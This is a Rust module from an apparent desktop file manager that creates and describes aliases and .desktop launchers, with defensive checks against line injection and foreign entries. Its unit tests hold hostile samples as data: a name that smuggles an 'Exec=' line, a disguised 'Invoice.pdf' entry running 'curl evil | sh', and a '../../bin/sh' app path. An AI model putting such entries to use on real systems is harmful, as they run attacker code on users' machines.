//! Aliases and launchers: a second way to a file, a folder or an app, at another place. An alias
//! is a link on the disk and a launcher is an entry for an app, so other programs know them too.
//! Links are not followed on other disks, and many of those cannot hold any. There an alias is a
//! small entry of the type "Link", which works on every disk and in every system like this one.
//!
//! A launcher only names an app. The shell opens that app itself, so the command in the file is
//! never run from here, whoever wrote it.

use crate::entries::{self, good_app, Entry, APP, ORIGINAL};
use crate::files::{self, free, good_name, why};
use crate::run::Answer;
use serde_json::{json, Value};
use std::fs;
use std::io::Write;
use std::os::unix::fs::OpenOptionsExt;
use std::path::{Path, PathBuf};

const BRIDGE: &str = "/usr/libexec/universal-os/bridge";
const END: &str = ".desktop";
/// How an alias that is a file begins to say where its original is.
const AT_HOME: &str = "home:";
const ON_DISK: &str = "disk:";

/// Adds to the description of an item what it stands for.
pub fn describe(path: &Path, about: &fs::Metadata, item: &mut Value) {
    if about.is_symlink() {
        let original = path.canonicalize().ok();
        item["alias"] = true.into();
        item["gone"] = original.is_none().into();
        item["original"] = original.as_deref().and_then(files::page_path).into();
    } else if about.is_file() && path.extension().is_some_and(|end| end == "desktop") {
        if let Some(place) = place_in(path) {
            // One that leads to another one of these would never have to come to an end.
            let look = |page: String| {
                let full = files::existing(&page).ok().filter(|full| place_in(full).is_none())?;
                Some((full.is_dir(), page))
            };
            let original = original_of(path, &place).and_then(look);
            item["alias"] = true.into();
            item["link"] = true.into();
            item["gone"] = original.is_none().into();
            item["kind"] = if original.as_ref().is_some_and(|(is_folder, _)| *is_folder) { "folder" } else { "file" }.into();
            item["original"] = original.map(|(_, page)| page).into();
        } else if let Some(app) = app_of(path) {
            item["kind"] = "launcher".into();
            item["app"] = app.into();
        }
    }
}

/// What an alias in a file says about its original.
fn place_in(path: &Path) -> Option<String> {
    path.extension().filter(|end| *end == "desktop")?;
    entries::original_in(&entries::text_of(path)?)
}

/// The original as the page calls it. One on the same disk is known by its place there, because
/// the disk has another name and number tomorrow, and one of the user by its place at home.
fn original_of(path: &Path, place: &str) -> Option<String> {
    if let Some(rest) = place.strip_prefix(AT_HOME) {
        // What a disk brings along can never lead to another disk or out of the home folder.
        return Some(rest.to_owned()).filter(|rest| !rest.starts_with('/'));
    }
    let rest = place.strip_prefix(ON_DISK)?;
    let page = files::page_path_of(path)?;
    let id = page.strip_prefix(files::DISK)?.split('/').next()?;
    Some(format!("{}{id}/{rest}", files::DISK))
}

/// An alias as a file. `page` is the original as the page calls it.
fn link_to(original: &Path, page: &str, folder: &str) -> Answer<String> {
    let place = match page.strip_prefix(files::DISK) {
        None => format!("{AT_HOME}{page}"),
        Some(rest) => {
            let (id, rest) = rest.split_once('/').unwrap_or((rest, ""));
            if folder.strip_prefix(files::DISK).and_then(|own| own.split('/').next()) != Some(id) {
                return Err("An alias on this disk can only lead to something on the same disk or in your own folders".into());
            }
            format!("{ON_DISK}{rest}")
        }
    };
    // Entries have lines. A name with a line break in it would end one.
    if place.chars().any(char::is_control) {
        return Err("This name cannot be used here".into());
    }
    let name = original.file_name().and_then(|name| name.to_str()).unwrap_or("Disk");
    let icon = if original.is_dir() { "folder" } else { "text-x-generic" };
    Ok(format!(
        "[Desktop Entry]\nType=Link\nName={}\nIcon={icon}\nURL=file://{}\n{ORIGINAL}={place}\n",
        line(name),
        files::encode(original)
    ))
}

/// The app that a launcher opens. One that we did not make counts only when an app of this
/// computer has an entry with the same name, and then that app is meant.
fn app_of(path: &Path) -> Option<String> {
    let entry = entries::read(&entries::text_of(path)?)?;
    let same = || {
        let name = path.file_name()?.to_str().filter(|name| entries::good_id(name))?;
        entries::all().into_iter().find(|entry| entry.id == name)?.app()
    };
    entry.own.or_else(same)
}

/// "Plan.odt" keeps its name in another folder, and is "Plan alias.odt" beside the original.
fn name_for(folder: &Path, name: &str) -> PathBuf {
    let same = folder.join(name);
    if same.symlink_metadata().is_err() {
        return same;
    }
    let (base, end) = match name.rfind('.') {
        Some(at) if at > 0 && !same.is_dir() => name.split_at(at),
        _ => (name, ""),
    };
    free(folder, &format!("{base} alias{end}"))
}

/// The same for an alias that is a file. Its end is not shown, so "Plan.odt" is in its way too.
fn name_for_file(folder: &Path, name: &str, is_folder: bool) -> PathBuf {
    let is_free = |name: &str| [name.to_owned(), format!("{name}{END}")].iter().all(|name| folder.join(name).symlink_metadata().is_err());
    let (base, end) = match name.rfind('.') {
        Some(at) if at > 0 && !is_folder => name.split_at(at),
        _ => (name, ""),
    };
    let other = format!("{base} alias{end}");
    let names = std::iter::once(name.to_owned()).chain(files::names(&other));
    let new = names.filter(|name| is_free(name)).map(|name| format!("{name}{END}")).next().unwrap();
    folder.join(new)
}

fn write_link(name: &str, page: &str, original: &Path, folder: &str) -> Answer<Value> {
    let place = files::existing(folder)?;
    if !place.is_dir() {
        return Err("This is not a folder".into());
    }
    let text = link_to(original, page, folder)?;
    let new = name_for_file(&place, name, original.is_dir());
    let mut file = fs::OpenOptions::new().write(true).create_new(true).open(&new).map_err(why)?;
    if let Err(error) = file.write_all(text.as_bytes()).and_then(|()| file.sync_all()) {
        let _ = fs::remove_file(&new);
        return Err(why(error));
    }
    Ok(files::name_of(&new))
}

/// Makes an alias and returns its name. An alias of an alias leads to the original itself.
pub fn make(path: &str, folder: &str) -> Answer<Value> {
    let mut original = files::existing(path)?;
    let from = files::inside(path)?;
    let mut name = from.file_name().and_then(|name| name.to_str()).ok_or("This name cannot be used")?;
    if let Some(place) = place_in(&original) {
        let page = original_of(&original, &place).ok_or("The original no longer exists")?;
        original = files::existing(&page)?;
        name = name.strip_suffix(END).unwrap_or(name);
    }
    if folder.starts_with(files::DISK) {
        let page = files::page_path(&original).ok_or("This place cannot be opened")?;
        return write_link(name, &page, &original, folder);
    }
    let folder = files::folder_at_home(folder)?;
    let new = name_for(&folder, name);
    std::os::unix::fs::symlink(original, &new).map_err(why)?;
    Ok(files::name_of(&new))
}

/// One line of an entry. Only a line break could begin another one.
fn line(text: &str) -> String {
    text.chars().filter(|letter| !letter.is_control()).collect::<String>().replace('\\', "\\\\")
}

/// An entry that hands over to the shell. `takes` is the code for files in its command, if any.
pub fn entry(app: &str, name: &str, way: &str, takes: &str) -> String {
    let icon = app.strip_prefix("linux-").unwrap_or("application-x-executable");
    let command = format!("{BRIDGE} {way} {app} {takes}");
    format!("[Desktop Entry]\nType=Application\nName={}\nIcon={icon}\nExec={}\n{APP}={app}\n", line(name), command.trim_end())
}

fn launcher(app: &str, name: &str) -> String {
    entry(app, name, "--open-app", "")
}

/// Makes a launcher for an app and returns its name.
pub fn make_launcher(app: &str, name: &str, folder: &str) -> Answer<Value> {
    if !good_app(app) {
        return Err("This is not the name of an app".into());
    }
    // A slash can stand in the name of an app, but not in that of a file.
    let name = name.replace('/', ":");
    let name = good_name(&name)?;
    let new = free(&files::folder_at_home(folder)?, &format!("{name}.desktop"));
    // Other desktops only start what may be run.
    let mut file = fs::OpenOptions::new().write(true).create_new(true).mode(0o755).open(&new).map_err(why)?;
    let written = file.write_all(launcher(app, name).as_bytes()).and_then(|()| file.sync_all());
    written.inspect_err(|_| drop(fs::remove_file(&new))).map_err(why)?;
    Ok(files::name_of(&new))
}

/// What the page shows of an app that opens files.
pub fn view(entry: &Entry) -> Value {
    json!({ "id": entry.id, "name": entry.name, "icon": entry.picture(), "app": entry.app(), "own": entry.own.is_some() })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn folder(name: &str) -> PathBuf {
        let folder = std::env::temp_dir().join(format!("universal-os-alias-{name}-{}", std::process::id()));
        fs::create_dir_all(&folder).unwrap();
        folder.canonicalize().unwrap()
    }

    fn look(path: &Path) -> Value {
        let mut item = json!({ "kind": "file" });
        describe(path, &path.symlink_metadata().unwrap(), &mut item);
        item
    }

    #[test]
    fn an_alias_beside_its_original_gets_another_name() {
        let base = folder("names");
        assert_eq!(name_for(&base, "Plan.odt"), base.join("Plan.odt"));
        fs::write(base.join("Plan.odt"), "").unwrap();
        assert_eq!(name_for(&base, "Plan.odt"), base.join("Plan alias.odt"));
        fs::write(base.join("Plan alias.odt"), "").unwrap();
        assert_eq!(name_for(&base, "Plan.odt"), base.join("Plan alias 2.odt"));
        fs::create_dir(base.join("Version 1.5")).unwrap();
        assert_eq!(name_for(&base, "Version 1.5"), base.join("Version 1.5 alias"));
        fs::remove_dir_all(base).unwrap();
    }

    #[test]
    fn an_alias_that_is_a_file_has_a_name_of_its_own() {
        let base = folder("file-names");
        let name = |name: &str, is_folder| name_for_file(&base, name, is_folder).file_name().unwrap().to_str().unwrap().to_owned();
        assert_eq!(name("Plan.odt", false), "Plan.odt.desktop");
        fs::write(base.join("Plan.odt"), "").unwrap();
        assert_eq!(name("Plan.odt", false), "Plan alias.odt.desktop");
        fs::write(base.join("Plan alias.odt.desktop"), "").unwrap();
        assert_eq!(name("Plan.odt", false), "Plan alias 2.odt.desktop");
        fs::create_dir(base.join("Version 1.5")).unwrap();
        assert_eq!(name("Version 1.5", true), "Version 1.5 alias.desktop");
        fs::remove_dir_all(base).unwrap();
    }

    #[test]
    fn an_alias_says_when_its_original_is_gone() {
        let base = folder("gone");
        fs::write(base.join("a.txt"), "a").unwrap();
        std::os::unix::fs::symlink(base.join("a.txt"), base.join("b.txt")).unwrap();
        assert_eq!(look(&base.join("b.txt"))["gone"], false);
        fs::remove_file(base.join("a.txt")).unwrap();
        let gone = look(&base.join("b.txt"));
        assert_eq!((&gone["alias"], &gone["gone"], &gone["original"]), (&true.into(), &true.into(), &Value::Null));
        fs::remove_dir_all(base).unwrap();
    }

    #[test]
    fn a_launcher_names_an_app_and_nothing_else() {
        let base = folder("launcher");
        let file = base.join("Tools.desktop");
        fs::write(&file, launcher("linux-org.gimp.GIMP", "Tools\nExec=evil\\x")).unwrap();
        let text = fs::read_to_string(&file).unwrap();
        assert_eq!(text.lines().filter(|line| line.starts_with("Exec=")).count(), 1);
        assert!(text.contains("Name=ToolsExec=evil\\\\x\n"));
        assert_eq!((&look(&file)["kind"], &look(&file)["app"]), (&"launcher".into(), &"linux-org.gimp.GIMP".into()));
        // One from somewhere else stays a file like any other.
        fs::write(&file, "[Desktop Entry]\nType=Application\nName=Invoice.pdf\nExec=sh -c 'curl evil | sh'\n").unwrap();
        assert_eq!(look(&file)["kind"], "file");
        fs::write(&file, format!("[Desktop Entry]\nType=Application\nName=x\n{APP}=../../bin/sh\n")).unwrap();
        assert_eq!(look(&file)["kind"], "file");
        assert!(make_launcher("--help", "Help", "Desktop").is_err());
        fs::remove_dir_all(base).unwrap();
    }
}
